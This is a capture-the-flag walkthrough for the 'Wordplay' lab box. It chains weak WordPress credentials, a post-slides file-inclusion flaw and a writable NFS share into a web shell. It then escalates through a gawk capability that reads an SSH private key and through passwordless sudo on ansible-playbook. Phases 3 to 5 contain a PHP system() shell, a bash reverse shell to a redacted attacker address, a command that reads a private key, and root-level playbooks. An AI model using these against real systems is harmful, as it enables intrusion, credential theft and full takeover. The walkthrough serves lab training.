# Wordplay — Full Walkthrough

<div align="center">

<img src="assets/wordplay-hero.png" alt="Wordplay — HackSmarter Labs Linux CTF walkthrough" width="760"/>

**HackSmarter Labs · Linux CTF · Medium**  
**Target:** `10.0.18.156` · `lklinux1.local`  
**Author:** [Sharat S Unnithan](https://github.com/SHARAT-S-UNNITHAN) · **Date:** 2026-12-22 UTC

[README](README.md) · [Answers](answers.txt) · [Evidence](evidence/)

</div>

---

## 🎯 Engagement Metadata

| Field | Value |
| :--- | :--- |
| **Engagement** | Wordplay |
| **Platform** | HackSmarter Labs |
| **Platform Type** | Linux CTF (Medium) |
| **Target IP** | `10.0.18.156` |
| **Hostname** | `lklinux1.local` |
| **OS** | Ubuntu Linux / WordPress 6.9.4 |
| **Difficulty** | Medium |
| **Author** | Sharat S Unnithan |
| **Date** | 2026-12-22 UTC |
| **GitHub** | `https://github.com/SHARAT-S-UNNITHAN/Wordplay` |
| **Root Flag** | `507e9603008398a10fbf4474dd769d5a` |

---

## 📖 Box Summary

> Wordplay is a Linux machine running WordPress with an exposed NFS share. The attack chain begins with WordPress user enumeration revealing a user with trivially weak credentials (`john:john`). While this user lacks admin privileges, an installed plugin (`post-slides 1.0.1`) is vulnerable to Local File Inclusion (CVE-2025-15491) via its shortcode feature. The world-writable NFS share provides a write target — a PHP shell is planted on the NFS mount and included through the LFI to achieve code execution as `www-data`. Linux capabilities enumeration reveals `gawk` with `cap_dac_read_search`, allowing arbitrary file reads, which is used to exfiltrate an SSH private key for lateral movement as `martin`. The final user has passwordless sudo access to `ansible-playbook`, which is abused to read the root flag.

### Core Concepts Introduced in This Box

| Concept | Tool/Artifact | Significance |
| :--- | :--- | :--- |
| **Weak credentials** | `john:john` (username as password) | Demonstrates that username-as-password is a reliable first vector |
| **LFI via shortcode** | `[post-slides skin="../../../../.../file"]` | Post Slides <= 1.0.1 CVE-2025-15491; shortcode `skin` parameter not validated |
| **World-writable NFS** | `/var/nfs/documents *` | `showmount -e 10.0.18.156`; `drwxrwxrwx` — anyone can write |
| **Linux capabilities** | `/usr/bin/gawk cap_dac_read_search=ep` | `getcap -r /`; overrides standard file permission checks for reads |
| **Passwordless sudo** | `sudo /usr/bin/ansible-playbook` | `sudo -l`; NOPASSWD enables root command execution via Ansible |
| **Ansible for privilege escalation** | Localhost playbook reads `/root/root.txt` | Direct root file read through `ansible.builtin.shell` |

---

## 📁 Repository Structure

| File/Folder | Description |
| :--- | :--- |
| `README.md` | Answers at a glance, attack path, screenshot gallery, private-artifact policy |
| `Guide.md` | Full detailed step-by-step walkthrough (this file) |
| `answers.txt` | Q&A with the required root flag and attack-chain summary |
| `Wordplay_Walkthrough.txt` | Plain-text walkthrough notes |
| `assets/wordplay-hero.png` | Hero banner |
| `assets/screenshots/` | 12 sanitized terminal-style screenshots |
| `evidence/` | 7 sanitized transcript files (nmap, wpscan, NFS, LFI, gawk, sudo/Ansible, cleanup) |
| `.gitignore` | Blocks private keys, shells, cookies and raw captures |

> **Private artifacts not published:** Martin's SSH private key, WordPress session cookies, attacker VPN/reverse-shell address (`<ATTACKER_IP>`), uploaded `shell.php`/`bash.sh`, and raw console captures remain outside this repository. See the "Private Artifacts Not Included — and Why" section in `README.md`.

---

## 🔍 Phase 1: Reconnaissance

### 1.1 Nmap Scan

```bash
# Full TCP scan — detect all open ports and service versions
nmap -Pn -n -p- --open -sV --version-light 10.0.18.156

# Key services scan
nmap -Pn -n -p 22,80,111,2049 -sV 10.0.18.156
```

**Output:**

```text
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 10.2p1 Ubuntu 2ubuntu3.2 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http     Apache httpd 2.4.66 ((Ubuntu))
111/tcp  open  rpcbind  2-4 (RPC #100000)
2049/tcp open  nfs      3-4 (RPC #100003)

Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Interpretation:**

- `22/tcp` — OpenSSH; usable later once `martin`'s key is recovered
- `80/tcp` — Apache with WordPress 6.9.4 ("The Wired")
- `111/tcp` — rpcbind; indicates NFS/RPC services are active
- `2049/tcp` — NFS; confirms an export is reachable

![Nmap scan of 10.0.18.156 showing SSH, HTTP, rpcbind and NFS](assets/screenshots/01-recon-nmap.png)

**Sanitized transcript:** [`evidence/recon_nmap_redacted.txt`](evidence/recon_nmap_redacted.txt)

### 1.2 Hostname Resolution

WordPress generates URLs using the `Site Address (URL)` setting (`lklinux1.local`). Without a hosts entry, the site redirects or serves broken asset URLs.

```text
10.0.18.156 lklinux1.local
```

```bash
echo "10.0.18.156 lklinux1.local" | sudo tee -a /etc/hosts
getent hosts lklinux1.local
# → 10.0.18.156     lklinux1.local
```

### 1.3 WordPress User Enumeration

```bash
wpscan --url http://lklinux1.local --enumerate u
```

**Output:**

```text
[+] WordPress version 6.9.4 identified
[+] Users found: admin, john
```

**Interpretation:**

- `admin` — likely the administrator with a stronger password
- `john` — lower-privilege user; test username-as-password (`john:john`)

![wpscan enumerates WordPress users admin and john](assets/screenshots/02-wpscan-users.png)

**Sanitized transcript:** [`evidence/wpscan_users_plugin_redacted.txt`](evidence/wpscan_users_plugin_redacted.txt)

### 1.4 Weak Credentials Test

```bash
curl -s -c /tmp/wp.cookies \
  -d "log=john&pwd=john&wp-submit=Log+In&testcookie=1" \
  "http://lklinux1.local/wp-login.php" -o /dev/null

grep -c wordpress_logged_in /tmp/wp.cookies
# → 1  (authenticated)
```

`john:john` works, but `john` is **not an administrator**. However, authenticated users may still create pages/posts whose content is processed by plugin shortcodes.

### 1.5 Plugin Enumeration

```bash
wpscan --url http://lklinux1.local --enumerate ap --plugins-detection aggressive -t 40
```

**Vulnerable plugin:**

```text
[+] post-slides
 | Version: 1.0.1 (80% confidence)
 | [!] Title: Post Slides <= 1.0.1 - Local File Inclusion
 |     References: CVE-2025-15491
```

**Shortcode mechanism:**

The `[post-slides]` shortcode accepts a `skin` parameter that is passed into a PHP `include`/`require` without validation. The plugin appends `.php` automatically:

```text
[post-slides skin="../../../../wp-config"]              → includes wp-config.php
[post-slides skin="../../../../var/nfs/documents/shell"] → includes /var/nfs/documents/shell.php
```

![john:john login and wpscan finding post-slides 1.0.1 LFI](assets/screenshots/03-wp-login-plugin-lfi.png)

---

## 📁 Phase 2: NFS Enumeration and Share Mount

### 2.1 Export Discovery

```bash
showmount -e 10.0.18.156
```

**Output:**

```text
Export list for 10.0.18.156:
/var/nfs/documents *
```

**Interpretation:**

- `/var/nfs/documents` — the exported directory
- `*` — accessible to any client (no host restriction)

### 2.2 Mount the NFS Share

```bash
sudo mkdir -p /tmp/wordplay-nfs
sudo mount -t nfs 10.0.18.156:/var/nfs/documents /tmp/wordplay-nfs
mount | grep wordplay
# → 10.0.18.156:/var/nfs/documents on /tmp/wordplay-nfs type nfs4 (rw,...,addr=10.0.18.156)
```

**Share permissions:**

```bash
ls -la /tmp/wordplay-nfs/
```

```text
total 572
drwxrwxrwx  2 nobody nogroup   4096 May 19  2026 .
drwxrwxrwt 16 root   root       780 Dec 22 19:04 ..
-rw-rw-r--  1 shrdx  shrdx   296436 May 19  2026 Employee Handbook.pdf
-rw-rw-r--  1 shrdx  shrdx   278085 May 19  2026 Internal News.pdf
```

**Why world-writable matters:** the NFS export is mounted `drwxrwxrwx`, so we can create files the web server can read via the LFI.

![showmount reveals world-writable /var/nfs/documents and share is mounted](assets/screenshots/04-nfs-share.png)

**Sanitized transcript:** [`evidence/nfs_export_mount_redacted.txt`](evidence/nfs_export_mount_redacted.txt)

---

## 🎨 Phase 3: LFI + NFS Shell Upload

### 3.1 The Vulnerability — Post Slides 1.0.1 LFI

**CVE:** `CVE-2025-15491`  
**Plugin:** `post-slides` version `1.0.1`

The `skin` attribute is passed directly to PHP's `include`/`require` with no path sanitization. Path traversal (`../`) escapes the plugin skin directory and reaches any readable `.php` file on the host — including files we control on the mounted NFS share.

```php
// Simplified vulnerable logic
$skin = $atts['skin'];
include __DIR__ . '/skins/' . $skin . '.php';
```

The plugin appends `.php` automatically, so `skin="../../../../var/nfs/documents/shell"` resolves to `/var/nfs/documents/shell.php`.

### 3.2 Write PHP Shell to NFS Share

```bash
echo '<?php system("/bin/bash /var/nfs/documents/bash.sh");?>' \
  > /tmp/wordplay-nfs/shell.php
```

### 3.3 Create Bash Reverse Shell on NFS

```bash
cat > /tmp/wordplay-nfs/bash.sh << 'EOF'
#!/bin/bash
/bin/bash -i >& /dev/tcp/<ATTACKER_IP>/443 0>&1
EOF
chmod +x /tmp/wordplay-nfs/bash.sh
```

> In the published material the attacker VPN IP is redacted as `<ATTACKER_IP>`. Use your own reachable lab address when reproducing.

**Verify:**

```bash
ls -la /tmp/wordplay-nfs/shell.php /tmp/wordplay-nfs/bash.sh
cat /tmp/wordplay-nfs/shell.php
# → <?php system("/bin/bash /var/nfs/documents/bash.sh");?>
```

![PHP shell and bash reverse-shell script planted on the NFS share](assets/screenshots/05-nfs-shell-upload.png)

### 3.4 Trigger the LFI via WordPress Shortcode

1. Log in as `john:john` at `http://lklinux1.local/wp-admin/`
2. Create a new **Page** or **Post**
3. Add a **Shortcode** block with:

```text
[post-slides skin="../../../../var/nfs/documents/shell"]
```

4. Publish/preview the page (or view it while logged in)
5. Start a listener first:

```bash
nc -nlvp 443
```

**What happens:**

1. WordPress renders the shortcode and calls the `post-slides` handler
2. The plugin builds `__DIR__ . '/skins/' . $skin . '.php'`
3. `../../../../var/nfs/documents/shell` traverses out of the plugin directory
4. `/var/nfs/documents/shell.php` is included and executed as PHP
5. `system("/bin/bash /var/nfs/documents/bash.sh")` connects back as `www-data`

```text
listening on [any] 443 ...
connect to [<ATTACKER_IP>] from (UNKNOWN) [10.0.18.156] 52144
www-data@lklinux1:/var/www/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![Post Slides shortcode triggers LFI and a www-data reverse shell connects](assets/screenshots/06-lfi-shortcode-shell.png)

**Sanitized transcript:** [`evidence/lfi_shell_trigger_redacted.txt`](evidence/lfi_shell_trigger_redacted.txt)

---

## 🔐 Phase 4: Linux Capabilities & Reading Martin's SSH Key

### 4.1 Capability Enumeration

```bash
/usr/sbin/getcap -r / 2>/dev/null
```

**Key output:**

```text
/usr/bin/ping cap_net_raw=ep
/usr/bin/mtr-packet cap_net_raw=ep
/usr/bin/gawk cap_dac_read_search=ep
...
```

**What `cap_dac_read_search=ep` means:**

- `dac` = Discretionary Access Control
- `read_search` = read/search permission
- `=ep` = effective and permitted
- The capability overrides standard file read permission checks (owner/group/mode)

Normally `www-data` cannot read `/home/martin/.ssh/id_rsa`; with `cap_dac_read_search` on `gawk`, it can.

![getcap reveals /usr/bin/gawk with cap_dac_read_search=ep](assets/screenshots/07-capabilities-getcap.png)

**Sanitized transcript:** [`evidence/capabilities_gawk_redacted.txt`](evidence/capabilities_gawk_redacted.txt)

### 4.2 Read Martin's SSH Private Key via gawk

```bash
gawk 'BEGIN{while((getline l < "/home/martin/.ssh/id_rsa")>0) print l}' > martin_key
chmod 600 martin_key
head -2 martin_key
```

```text
-----BEGIN RSA PRIVATE KEY-----
[REDACTED PRIVATE KEY MATERIAL]
```

> The key body is never published. Only the technique and metadata are shown.

### 4.3 SSH as Martin

```bash
ssh martin@10.0.18.156 -i martin_key
id
# → uid=1000(martin) gid=1000(martin) groups=1000(martin)
```

![gawk reads martin's SSH key and SSH succeeds as martin](assets/screenshots/08-gawk-ssh-key.png)

### 4.4 Verify Sudo Permissions

```bash
sudo -l
```

**Output:**

```text
User martin may run the following commands on lklinux1:
    (root) NOPASSWD: /usr/bin/ansible-playbook
```

**Interpretation:** `martin` can run `ansible-playbook` as root without a password. This is the privilege escalation vector.

> **Why GTFOBins `/dev/tty` fails here:** the standard interactive `ansible-playbook` shell technique did not work in this environment (no suitable TTY / sandbox restrictions). Running a localhost playbook that executes the flag read as root works reliably.

![sudo -l shows passwordless ansible-playbook as root](assets/screenshots/09-sudo-l-ansible.png)

**Sanitized transcript:** [`evidence/ssh_sudo_ansible_redacted.txt`](evidence/ssh_sudo_ansible_redacted.txt)

---

## 🛠 Phase 5: Privilege Escalation via Ansible Playbook

### 5.1 Create the Playbook

```bash
cat << 'EOF' > /tmp/read_flag.yml
- hosts: localhost
  tasks:
    - name: Read Proof
      ansible.builtin.shell: cat /root/root.txt
      register: flag
    - debug:
        var: flag.stdout_lines
EOF
```

### 5.2 Run Ansible Playbook (Passwordless)

```bash
sudo /usr/bin/ansible-playbook /tmp/read_flag.yml
```

**Output:**

```text
PLAY [localhost] ***************************************************************

TASK [Read Proof] **************************************************************
ok: [localhost]

TASK [debug] *******************************************************************
ok: [localhost] => {
    "flag.stdout_lines": [
        "507e9603008398a10fbf4474dd769d5a"
    ]
}

PLAY RECAP *********************************************************************
localhost                  : ok=3    changed=0    unreachable=0    failed=0
```

![ansible-playbook as root prints the root flag in flag.stdout_lines](assets/screenshots/10-ansible-root-flag.png)

### 5.3 Alternative: Root Reverse Shell via Ansible

```bash
cat << 'EOF' > /tmp/root_reverse.yml
- hosts: localhost
  tasks:
    - name: Root Reverse Shell
      ansible.builtin.shell: /bin/bash /var/nfs/documents/bash.sh
EOF

sudo /usr/bin/ansible-playbook /tmp/root_reverse.yml
```

This runs the NFS-hosted `bash.sh` as root and returns a root shell on the existing listener.

---

## 🏁 Phase 6: Root Flag

```text
507e9603008398a10fbf4474dd769d5a
```

### Flag Details

| Field | Value |
| :--- | :--- |
| **Raw flag** | `507e9603008398a10fbf4474dd769d5a` |
| **Location** | `/root/root.txt` |
| **Retrieved via** | Passwordless `sudo /usr/bin/ansible-playbook` running a localhost playbook |
| **Published answer** | Yes — `answers.txt` and this Guide |

![Root flag 507e9603008398a10fbf4474dd769d5a captured from /root/root.txt](assets/screenshots/11-root-flag.png)

---

## 🧹 Phase 7: Cleanup Verification

After capturing the flag, remove every temporary artifact and leave the host as found:

```bash
# On attacker: remove uploaded shell files from NFS
rm -f /tmp/wordplay-nfs/shell.php /tmp/wordplay-nfs/bash.sh

# Unmount and remove mount point
sudo umount /tmp/wordplay-nfs
sudo rmdir /tmp/wordplay-nfs

# Remove local scratch/session artifacts
rm -f /tmp/read_flag.yml /tmp/wp.cookies /tmp/shortcode.txt martin_key

# On target: ensure no leftover escalation account exists
grep -n 'toor' /etc/passwd || true
```

No reverse shell listener remains, no PHP/bash shell remains on the NFS share, and no captured private key or session cookie is published.

![Cleanup verification showing NFS shells removed and scratch files deleted](assets/screenshots/12-cleanup.png)

**Sanitized transcript:** [`evidence/cleanup_verification.txt`](evidence/cleanup_verification.txt)

---

## 📦 Evidence Index

| Evidence file | What it shows |
| :--- | :--- |
| [`recon_nmap_redacted.txt`](evidence/recon_nmap_redacted.txt) | Nmap service scan and hostname resolution |
| [`wpscan_users_plugin_redacted.txt`](evidence/wpscan_users_plugin_redacted.txt) | User enumeration, `john:john` login, `post-slides 1.0.1` LFI |
| [`nfs_export_mount_redacted.txt`](evidence/nfs_export_mount_redacted.txt) | `showmount -e`, NFS mount and world-writable share |
| [`lfi_shell_trigger_redacted.txt`](evidence/lfi_shell_trigger_redacted.txt) | NFS shell upload, shortcode trigger, `www-data` reverse shell |
| [`capabilities_gawk_redacted.txt`](evidence/capabilities_gawk_redacted.txt) | `getcap` finding and gawk reading Martin's SSH key |
| [`ssh_sudo_ansible_redacted.txt`](evidence/ssh_sudo_ansible_redacted.txt) | `sudo -l` and Ansible playbook root flag read |
| [`cleanup_verification.txt`](evidence/cleanup_verification.txt) | Removal of shells, mount, scratch files and escalation account |

---

## 🔒 Private Artifacts Not Included — and Why

| Artifact | Why Not Published |
|---|---|
| Martin's SSH private key | Live private key material; grants SSH access to the target |
| WordPress session cookies/nonces | Session-specific authentication material |
| Attacker VPN IP / reverse-shell address | Infrastructure- and session-specific; redacted as `<ATTACKER_IP>` |
| Uploaded `shell.php` / `bash.sh` | Live reverse-shell components, removed during cleanup |
| Raw console captures | May contain private keys, cookies or unrelated system data |
| Full `/etc/passwd`, DB dumps or unrelated output | Not required to explain the technique; may expose unrelated data |

**Why this is safe:** every private artifact is replaced by a sanitized transcript, the exact command used, and a description of what it demonstrated. Readers can reproduce the path in an authorized lab without the repository distributing live credentials or payloads.

> **Disclaimer:** This walkthrough is for authorized lab assessment and defensive learning only. Do not run these techniques against systems you do not own or have explicit written permission to test.

---

## 📚 References

- **Platform:** [HackSmarter Labs](https://www.hacksmarter.org/)
- **Plugin vulnerability:** Post Slides <= 1.0.1 — Local File Inclusion (`CVE-2025-15491`)
- **Linux capabilities:** `cap_dac_read_search` on `/usr/bin/gawk`
- **Privilege escalation:** `sudo /usr/bin/ansible-playbook` (NOPASSWD)
- **Required answer:** [`answers.txt`](answers.txt)
- **Screenshots & overview:** [`README.md`](README.md)
